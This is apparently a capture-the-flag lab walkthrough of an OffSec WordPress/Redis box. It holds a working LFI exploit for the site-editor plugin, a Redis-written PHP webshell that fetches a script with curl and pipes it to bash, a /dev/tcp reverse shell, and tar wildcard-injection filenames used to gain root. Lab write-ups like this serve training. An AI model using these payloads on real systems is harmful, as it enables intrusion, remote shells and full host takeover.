## Initial Foothold

Port scan `192.168.111.166`
```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
| ssh-hostkey: 
|   2048 74:ba:20:23:89:92:62:02:9f:e7:3d:3b:83:d4:d9:6c (RSA)
|   256 54:8f:79:55:5a:b0:3a:69:5a:d5:72:39:64:fd:07:4e (ECDSA)
|_  256 7f:5d:10:27:62:ba:75:e9:bc:c8:4f:e2:72:87:d4:e2 (ED25519)
80/tcp open  http    Apache httpd 2.4.38 ((Debian))
|_http-generator: WordPress 5.7.2
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-server-header: Apache/2.4.38 (Debian)
|_http-title: Readys &#8211; Just another WordPress site
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
6379/tcp open  redis   Redis key-value store  
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
NSE: Script Post-scanning.
```
Ports
- 80 (web) - wordpress page. Wordpress login and `admin:admin` did not work.
Do a couple of wpscans. Enumerate plugins.
```
──(kali㉿kali)-[~/offsec/readys]
└─$ wpscan --url http://192.168.111.166/ --plugins-detection aggressive --disable-tls-checks
_______________________________________________________________
         __          _______   _____
         \ \        / /  __ \ / ____|
          \ \  /\  / /| |__) | (___   ___  __ _ _ __ ®
           \ \/  \/ / |  ___/ \___ \ / __|/ _` | '_ \
            \  /\  /  | |     ____) | (__| (_| | | | |
             \/  \/   |_|    |_____/ \___|\__,_|_| |_|

         WordPress Security Scanner by the WPScan Team
                         Version 3.8.28
       Sponsored by Automattic - https://automattic.com/
       @_WPScan_, @ethicalhack3r, @erwan_lr, @firefart
_______________________________________________________________

[+] URL: http://192.168.111.166/ [192.168.111.166]
[+] Started: Sun Dec 13 06:56:32 2026

Interesting Finding(s):

[+] Headers
 | Interesting Entry: Server: Apache/2.4.38 (Debian)
 | Found By: Headers (Passive Detection)
 | Confidence: 100%

[+] XML-RPC seems to be enabled: http://192.168.111.166/xmlrpc.php
 | Found By: Direct Access (Aggressive Detection)
 | Confidence: 100%
 | References:
 |  - http://codex.wordpress.org/XML-RPC_Pingback_API
 |  - https://www.rapid7.com/db/modules/auxiliary/scanner/http/wordpress_ghost_scanner/
 |  - https://www.rapid7.com/db/modules/auxiliary/dos/http/wordpress_xmlrpc_dos/
 |  - https://www.rapid7.com/db/modules/auxiliary/scanner/http/wordpress_xmlrpc_login/
 |  - https://www.rapid7.com/db/modules/auxiliary/scanner/http/wordpress_pingback_access/

[+] WordPress readme found: http://192.168.111.166/readme.html
 | Found By: Direct Access (Aggressive Detection)
 | Confidence: 100%

[+] Upload directory has listing enabled: http://192.168.111.166/wp-content/uploads/
 | Found By: Direct Access (Aggressive Detection)
 | Confidence: 100%

[+] The external WP-Cron seems to be enabled: http://192.168.111.166/wp-cron.php
 | Found By: Direct Access (Aggressive Detection)
 | Confidence: 60%
 | References:
 |  - https://www.iplocation.net/defend-wordpress-from-ddos
 |  - https://github.com/wpscanteam/wpscan/issues/1299

[+] WordPress version 5.7.2 identified (Insecure, released on 2021-05-12).
 | Found By: Rss Generator (Passive Detection)
 |  - http://192.168.111.166/index.php/feed/, <generator>https://wordpress.org/?v=5.7.2</generator>
 |  - http://192.168.111.166/index.php/comments/feed/, <generator>https://wordpress.org/?v=5.7.2</generator>

[+] WordPress theme in use: twentytwentyone
 | Location: http://192.168.111.166/wp-content/themes/twentytwentyone/
 | Last Updated: 2026-05-20T00:00:00.000Z
 | Readme: http://192.168.111.166/wp-content/themes/twentytwentyone/readme.txt
 | [!] The version is out of date, the latest version is 2.8
 | Style URL: http://192.168.111.166/wp-content/themes/twentytwentyone/style.css?ver=1.3
 | Style Name: Twenty Twenty-One
 | Style URI: https://wordpress.org/themes/twentytwentyone/
 | Description: Twenty Twenty-One is a blank canvas for your ideas and it makes the block editor your best brush. Wi...
 | Author: the WordPress team
 | Author URI: https://wordpress.org/
 |
 | Found By: Css Style In Homepage (Passive Detection)
 |
 | Version: 1.3 (80% confidence)
 | Found By: Style (Passive Detection)
 |  - http://192.168.111.166/wp-content/themes/twentytwentyone/style.css?ver=1.3, Match: 'Version: 1.3'

[+] Enumerating All Plugins (via Aggressive Methods)
 Checking Known Locations - Time: 00:10:57 <======================================================================> (142672 / 142672) 100.00% Time: 00:10:57
[+] Checking Plugin Versions (via Passive and Aggressive Methods)

[i] Plugin(s) Identified:

[+] akismet
 | Location: http://192.168.111.166/wp-content/plugins/akismet/
 | Last Updated: 2026-08-18T23:42:00.000Z
 | Readme: http://192.168.111.166/wp-content/plugins/akismet/readme.txt
 | [!] The version is out of date, the latest version is 5.7.2
 |
 | Found By: Known Locations (Aggressive Detection)
 |  - http://192.168.111.166/wp-content/plugins/akismet/, status: 200
 |
 | Version: 4.1.9 (100% confidence)
 | Found By: Readme - Stable Tag (Aggressive Detection)
 |  - http://192.168.111.166/wp-content/plugins/akismet/readme.txt
 | Confirmed By: Readme - ChangeLog Section (Aggressive Detection)
 |  - http://192.168.111.166/wp-content/plugins/akismet/readme.txt

[+] https://github.com/placetopay/woocommerce-gateway-placetopay
 | Location: http://192.168.111.166/wp-content/plugins/https://github.com/placetopay/woocommerce-gateway-placetopay/
 |
 | Found By: Known Locations (Aggressive Detection)
 |  - https://github.com/placetopay/woocommerce-gateway-placetopay/, status: 200
 |
 | The version could not be determined.

[+] site-editor
 | Location: http://192.168.111.166/wp-content/plugins/site-editor/
 | Latest Version: 1.1.1 (up to date)
 | Last Updated: 2017-05-02T23:34:00.000Z
 | Readme: http://192.168.111.166/wp-content/plugins/site-editor/readme.txt
 |
 | Found By: Known Locations (Aggressive Detection)
 |  - http://192.168.111.166/wp-content/plugins/site-editor/, status: 200
 |
 | Version: 1.1.1 (80% confidence)
 | Found By: Readme - Stable Tag (Aggressive Detection)
 |  - http://192.168.111.166/wp-content/plugins/site-editor/readme.txt

[+] Enumerating Config Backups (via Passive and Aggressive Methods)
 Checking Config Backups - Time: 00:00:00 <=============================================================================> (137 / 137) 100.00% Time: 00:00:00

[i] No Config Backups Found.

[!] No WPScan API Token given, as a result vulnerability data has not been output.
[!] You can get a free API token with 25 daily requests by registering at https://wpscan.com/register

[+] Finished: Sun Dec 13 07:07:52 2026
[+] Requests Done: 142859
[+] Cached Requests: 13
[+] Data Sent: 38.698 MB
[+] Data Received: 19.739 MB
[+] Memory used: 577.621 MB
[+] Elapsed time: 00:11:20
```
Enumerate users. admin found.
```
┌──(kali㉿kali)-[~/offsec/readys]
└─$ wpscan --url http://192.168.111.166/ --enumerate ap,u,t --disable-tls-checks
...
...
[+] Enumerating Users (via Passive and Aggressive Methods)
 Brute Forcing Author IDs - Time: 00:00:00 <==============================================================================> (10 / 10) 100.00% Time: 00:00:00

[i] User(s) Identified:

[+] admin
 | Found By: Author Posts - Author Pattern (Passive Detection)
 | Confirmed By:
 |  Rss Generator (Passive Detection)
 |  Wp Json Api (Aggressive Detection)
 |   - http://192.168.111.166/index.php/wp-json/wp/v2/users/?per_page=100&page=1
 |  Author Id Brute Forcing - Author Pattern (Aggressive Detection)
 |  Login Error Messages (Aggressive Detection)
```
Brute force admin password. Failed.
```
┌──(kali㉿kali)-[~/offsec/readys]
└─$ wpscan --url http://192.168.111.166/ --usernames admin --passwords /usr/share/wordlists/rockyou.txt -t 100 --disable-tls-checks
...
...
[+] Performing password attack on Wp Login against 1 user/s
Try admin / ...
```

From enumerating plugins, we got `akismet v4.1.9`,` woocommerce` and `site editor v1.1.1`.

We got nothing much for akismet v4.1.9 and woocommerce without a version number. But we found an LFI on site editor v1.1.1. https://www.exploit-db.com/exploits/44340
```
┌──(kali㉿kali)-[~/offsec/readys]
└─$ curl -v http://192.168.111.166/wp-content/plugins/site-editor/editor/extensions/pagebuilder/includes/ajax_shortcode_pattern.php?ajax_path=/etc/passwd
*   Trying 192.168.111.166:80...
* Established connection to 192.168.111.166 (192.168.111.166 port 80) from 192.168.45.161 port 55424 
* using HTTP/1.x
> GET /wp-content/plugins/site-editor/editor/extensions/pagebuilder/includes/ajax_shortcode_pattern.php?ajax_path=/etc/passwd HTTP/1.1
> Host: 192.168.111.166
> User-Agent: curl/8.20.0
> Accept: */*
> 
* Request completely sent off
< HTTP/1.1 200 OK
< Date: Sun, 13 Dec 2026 13:12:07 GMT
< Server: Apache/2.4.38 (Debian)
< Vary: Accept-Encoding
< Content-Length: 1530
< Content-Type: text/html; charset=UTF-8
< 
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/var/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
_apt:x:100:65534::/nonexistent:/usr/sbin/nologin
systemd-timesync:x:101:102:systemd Time Synchronization,,,:/run/systemd:/usr/sbin/nologin
systemd-network:x:102:103:systemd Network Management,,,:/run/systemd:/usr/sbin/nologin
systemd-resolve:x:103:104:systemd Resolver,,,:/run/systemd:/usr/sbin/nologin
messagebus:x:104:110::/nonexistent:/usr/sbin/nologin
sshd:x:105:65534::/run/sshd:/usr/sbin/nologin
systemd-coredump:x:999:999:systemd Core Dumper:/:/usr/sbin/nologin
mysql:x:106:112:MySQL Server,,,:/nonexistent:/bin/false
redis:x:107:114::/var/lib/redis:/usr/sbin/nologin
alice:x:1000:1000::/home/alice:/bin/bash
* Connection #0 to host 192.168.111.166:80 left intact
{"success":true,"data":{"output":[]}}         
```

We now know user alice exist. Perhaps we can take her ssh keys. Failed.
```
┌──(kali㉿kali)-[~/offsec/readys]
└─$ curl -v http://192.168.111.166/wp-content/plugins/site-editor/editor/extensions/pagebuilder/includes/ajax_shortcode_pattern.php?ajax_path=/home/alice/.ssh/id_rsa
*   Trying 192.168.111.166:80...
* Established connection to 192.168.111.166 (192.168.111.166 port 80) from 192.168.45.161 port 43106 
* using HTTP/1.x
> GET /wp-content/plugins/site-editor/editor/extensions/pagebuilder/includes/ajax_shortcode_pattern.php?ajax_path=/home/alice/.ssh/id_rsa HTTP/1.1
> Host: 192.168.111.166
> User-Agent: curl/8.20.0
> Accept: */*
> 
* Request completely sent off
< HTTP/1.1 200 OK
< Date: Sun, 13 Dec 2026 13:15:02 GMT
< Server: Apache/2.4.38 (Debian)
< Vary: Accept-Encoding
< Content-Length: 72
< Content-Type: text/html; charset=UTF-8
< 
* Connection #0 to host 192.168.111.166:80 left intact
{"success":false,"message":"Error: didn't load shortcodes pattern file"}                                                                                                                                                            
┌──(kali㉿kali)-[~/offsec/readys]
└─$ curl -v http://192.168.111.166/wp-content/plugins/site-editor/editor/extensions/pagebuilder/includes/ajax_shortcode_pattern.php?ajax_path=/home/alice/.ssh/authorized_keys
*   Trying 192.168.111.166:80...
* Established connection to 192.168.111.166 (192.168.111.166 port 80) from 192.168.45.161 port 50514 
* using HTTP/1.x
> GET /wp-content/plugins/site-editor/editor/extensions/pagebuilder/includes/ajax_shortcode_pattern.php?ajax_path=/home/alice/.ssh/authorized_keys HTTP/1.1
> Host: 192.168.111.166
> User-Agent: curl/8.20.0
> Accept: */*
> 
* Request completely sent off
< HTTP/1.1 200 OK
< Date: Sun, 13 Dec 2026 13:15:39 GMT
< Server: Apache/2.4.38 (Debian)
< Vary: Accept-Encoding
< Content-Length: 72
< Content-Type: text/html; charset=UTF-8
< 
* Connection #0 to host 192.168.111.166:80 left intact
{"success":false,"message":"Error: didn't load shortcodes pattern file"}                                                                                                                         
┌──(kali㉿kali)-[~/offsec/readys]
└─$ curl -v http://192.168.111.166/wp-content/plugins/site-editor/editor/extensions/pagebuilder/includes/ajax_shortcode_pattern.php?ajax_path=/home/alice/.ssh/id_ed25519     
*   Trying 192.168.111.166:80...
* Established connection to 192.168.111.166 (192.168.111.166 port 80) from 192.168.45.161 port 57528 
* using HTTP/1.x
> GET /wp-content/plugins/site-editor/editor/extensions/pagebuilder/includes/ajax_shortcode_pattern.php?ajax_path=/home/alice/.ssh/id_ed25519 HTTP/1.1
> Host: 192.168.111.166
> User-Agent: curl/8.20.0
> Accept: */*
> 
* Request completely sent off
< HTTP/1.1 200 OK
< Date: Sun, 13 Dec 2026 13:15:47 GMT
< Server: Apache/2.4.38 (Debian)
< Vary: Accept-Encoding
< Content-Length: 72
< Content-Type: text/html; charset=UTF-8
< 
* Connection #0 to host 192.168.111.166:80 left intact
{"success":false,"message":"Error: didn't load shortcodes pattern file"}           
```

We see redis port open. Maybe we are supposed to login to it.
```
┌──(kali㉿kali)-[~/offsec/readys]
└─$ curl -v http://192.168.111.166/wp-content/plugins/site-editor/editor/extensions/pagebuilder/includes/ajax_shortcode_pattern.php?ajax_path=/etc/redis/redis.conf > redis.conf
*   Trying 192.168.111.166:80...
* Established connection to 192.168.111.166 (192.168.111.166 port 80) from 192.168.45.161 port 50312 
  % Total    % Received % Xferd  Average Speed  Time    Time    Time   Current
                                 Dload  Upload  Total   Spent   Left   Speed
  0      0   0      0   0      0      0      0                              0* using HTTP/1.x
> GET /wp-content/plugins/site-editor/editor/extensions/pagebuilder/includes/ajax_shortcode_pattern.php?ajax_path=/etc/redis/redis.conf HTTP/1.1
> Host: 192.168.111.166
> User-Agent: curl/8.20.0
> Accept: */*
> 
* Request completely sent off
< HTTP/1.1 200 OK
< Date: Sun, 13 Dec 2026 13:29:07 GMT
< Server: Apache/2.4.38 (Debian)
< Vary: Accept-Encoding
< Transfer-Encoding: chunked
< Content-Type: text/html; charset=UTF-8
< 
{ [6761 bytes data]
100  61899   0  61899   0      0 580.1k      0                              0
* Connection #0 to host 192.168.111.166:80 left intact


#On line 507 
requirepass Ready4Redis?
```

We get the redis password `Ready4Redis?`. Login
```
┌──(kali㉿kali)-[~/offsec/readys]
└─$ redis-cli -h 192.168.111.166                   
192.168.111.166:6379> AUTH Ready4Redis?
OK
```

From here, we take inspiration from hacktricks. We set our directory and make a new exe.php to do RFI.
https://hacktricks.wiki/network-services-pentesting/6379-pentesting-redis.html#php-webshell
```
192.168.111.166:6379> config set dir /opt/redis-files
OK
192.168.111.166:6379> config set dbfilename exe.php
OK
```

We then set the exe.php to curl a reverse shell we created and pipe it with bash so it executes the shell. Then we open a listener at port 6379.
```
## shell.sh
#!/bin/bash
bash -i >& /dev/tcp/192.168.45.161/6379 0>&1

192.168.111.166:6379> set test '<?php system("curl http://192.168.45.161/shell.sh | bash"); ?>'
OK
192.168.111.166:6379> save
OK
```

Reverse shell caught.
## Privesc
- `sudo -l` - nothing 
- Check SUID - nothing 
- Check capabilities - nothing

Check crontab. Backup.sh is executing every 3 minutes as root.
```
alice@readys:/home/alice$ cat /etc/crontab; ls -la /etc/cron.*
*/3 * * * * root /usr/local/bin/backup.sh
/etc/cron.d:
total 16
drwxr-xr-x  2 root root 4096 Nov 12  2021 .
drwxr-xr-x 76 root root 4096 Nov 17  2021 ..
-rw-r--r--  1 root root  102 Oct 11  2019 .placeholder
-rw-r--r--  1 root root  712 Dec 17  2018 php

/etc/cron.daily:
total 40
drwxr-xr-x  2 root root 4096 Nov 12  2021 .
drwxr-xr-x 76 root root 4096 Nov 17  2021 ..
-rw-r--r--  1 root root  102 Oct 11  2019 .placeholder
-rwxr-xr-x  1 root root  539 Aug  8  2020 apache2
-rwxr-xr-x  1 root root 1478 May 12  2020 apt-compat
-rwxr-xr-x  1 root root  355 Dec 29  2017 bsdmainutils
-rwxr-xr-x  1 root root 1187 Apr 18  2019 dpkg
-rwxr-xr-x  1 root root  377 Aug 28  2018 logrotate
-rwxr-xr-x  1 root root 1123 Feb 10  2019 man-db
-rwxr-xr-x  1 root root  249 Sep 27  2017 passwd

/etc/cron.hourly:
total 12
drwxr-xr-x  2 root root 4096 Oct 20  2020 .
drwxr-xr-x 76 root root 4096 Nov 17  2021 ..
-rw-r--r--  1 root root  102 Oct 11  2019 .placeholder

/etc/cron.monthly:
total 12
drwxr-xr-x  2 root root 4096 Oct 20  2020 .
drwxr-xr-x 76 root root 4096 Nov 17  2021 ..
-rw-r--r--  1 root root  102 Oct 11  2019 .placeholder

/etc/cron.weekly:
total 16
drwxr-xr-x  2 root root 4096 Oct 20  2020 .
drwxr-xr-x 76 root root 4096 Nov 17  2021 ..
-rw-r--r--  1 root root  102 Oct 11  2019 .placeholder
-rwxr-xr-x  1 root root  813 Feb 10  2019 man-db
alice@readys:/home/alice$ ls -lah /usr/local/bin/backup.sh
-rwxr-xr-x 1 root root 122 Nov 17  2021 /usr/local/bin/backup.sh
```

We check the script and its doing tar on /opt/backups/website.tar *
```
alice@readys:/home/alice$ cat /usr/local/bin/backup.sh
#!/bin/bash

cd /var/www/html
if [ $(find . -type f -mmin -3 | wc -l) -gt 0 ]; then
tar -cf /opt/backups/website.tar *
fi
```

Create shell.sh and abuse the tar vulnerability.
```
nano shell.sh
#!/bin/sh
chmod u+s /bin/bash

chmod +x shell.sh 

touch -- '--checkpoint=1'
touch -- '--checkpoint-action=exec=sh shell.sh'
```

Wait 3minutes. Get root.
```
alice@readys:/var/www/html$ ls -la /bin/bash
-rwsr-xr-x 1 root root 1168776 Apr 18  2019 /bin/bash
alice@readys:/var/www/html$ bash -p
bash-5.0# whoami
root
```
### Notes:
You've mixed up tar's two sides — the **destination** and the **source**. Let me label the command:

```
tar  -c  -f /opt/backups/website.tar   *
     │    │                            │
     │    │                            └─ WHAT to archive (source files)
     │    └─ WHERE to write the archive (destination file)
     └─ create mode
```

- **`-f /opt/backups/website.tar`** — the `-f` flag means "the archive file is the next argument." So `/opt/backups/website.tar` is just the **output** — the tarball tar creates. tar _writes_ there.
- **`*`** — a completely separate argument. It's the list of files to _put into_ the archive. This is the **input**.

So `/opt/backups` is only the drop location for the finished tarball. It's not what gets globbed, and it's not where you plant anything.

Now the key part — **why `/var/www/html`?** Look at the line right above it in the script:

bash

```bash
cd /var/www/html
...
tar -cf /opt/backups/website.tar *
```

That `cd` changes the working directory to `/var/www/html` first. And `*` is expanded by the **shell, relative to the current directory**. So at the moment tar runs, the shell has already turned `*` into "every file in `/var/www/html`." tar never sees a literal `*` — it sees the actual filenames from that folder.

Put together: tar reads **from `/var/www/html`** (that's the `*`) and writes **to `/opt/backups/website.tar`** (that's the `-f`). Two different directories, two different roles.